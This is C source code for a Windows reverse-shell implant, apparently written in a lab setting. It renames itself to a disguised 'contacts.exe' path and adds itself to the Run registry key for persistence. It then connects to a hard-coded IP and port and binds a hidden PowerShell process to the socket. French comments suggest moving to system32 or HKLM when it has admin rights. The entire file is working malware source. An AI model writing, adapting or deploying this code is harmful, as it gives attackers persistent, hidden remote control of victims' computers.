#include <winsock2.h>
#include <stdio.h>
#include <winreg.h>
#pragma comment(lib,"ws2_32")

WSADATA wsaData;
SOCKET Winsock;
struct sockaddr_in hax; 
char ip_addr[16] = "192.168.1.20"; 
char port[6] = "7777";            

STARTUPINFO si;
PROCESS_INFORMATION pi;

char *destFileLocation;

int main(int argc, char** argv)
{
    moveFileToStealthLocation(argv[0]);
    addToRegistry();

    WSAStartup(MAKEWORD(2, 2), &wsaData);
    Winsock = WSASocket(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, 0, 0);

    struct hostent *host; 
    host = gethostbyname(ip_addr);
    strcpy_s(ip_addr, 16, inet_ntoa(*((struct in_addr *)host->h_addr)));

    hax.sin_family = AF_INET;
    hax.sin_port = htons(atoi(port));
    hax.sin_addr.s_addr = inet_addr(ip_addr);

    WSAConnect(Winsock, (SOCKADDR*)&hax, sizeof(hax), NULL, NULL, NULL, NULL);

    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW; 
    si.hStdInput = si.hStdOutput = si.hStdError = (HANDLE)Winsock;

    TCHAR cmd[255] = TEXT("cmd.exe");
    TCHAR powershell[255] = TEXT("powershell.exe");

    CreateProcess(NULL, powershell, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi);

    return 0;
}

void moveFileToStealthLocation(char *currentPath){
    destFileLocation = "C:\\Users\\lab\\Contacts\\contacts.exe"; // mettre dans system32 ou autre si admin

    rename(currentPath, destFileLocation);
}

void addToRegistry(){
    HKEY hKey;
    LPCSTR *subKeyName = "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run";
    LPCSTR *valueName = "ReverseShell";
    LPCSTR *data = destFileLocation;

    LONG openReg = RegOpenKeyExA(HKEY_CURRENT_USER, subKeyName, 0, KEY_WRITE, &hKey); // TODO: mettre HKEY_LOCAL_MACHINE si admin
    LONG setReg = RegSetValueExA(hKey, valueName, 0, REG_SZ, data, strlen(data)+1);

    //clean up after ourselves
    RegCloseKey(hKey);
}